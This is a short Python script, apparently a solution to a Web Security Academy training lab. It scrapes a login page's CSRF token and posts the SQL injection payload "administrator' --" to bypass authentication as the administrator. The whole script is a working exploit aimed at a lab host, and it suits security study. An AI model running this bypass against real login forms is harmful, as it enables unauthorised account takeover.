"""
Task: Exploit a SQL injection vulnerability in the login form of a web application to bypass authentication and gain access to an administrator account.
Description: This script sends an HTTP GET request to the login page to retrieve the CSRF token, then sends an HTTP POST request with a SQL injection payload in the username field to bypass authentication.
The payload used in the username field is "administrator' --", which comments out the rest of the SQL query and allows the attacker to log in as the administrator without providing a valid password.
"""

import requests
from bs4 import BeautifulSoup

def extract_csrf_token(html_response):
    soup = BeautifulSoup(html_response, 'html.parser')
    csrf_token = soup.find('input', {'name': 'csrf'})['value']
    return csrf_token

session = requests.session()
base_url = 'https://0ac100e004667c6b800c08aa009700e2.web-security-academy.net'

login_url = f"{base_url}/login"
get_reponse = session.get(login_url)
csrf_token = extract_csrf_token(get_reponse.text)
payload = {
    "username": "administrator' --",
    "password": "password",
    "csrf": csrf_token
}
response = session.post(login_url, data=payload)
print(response.text)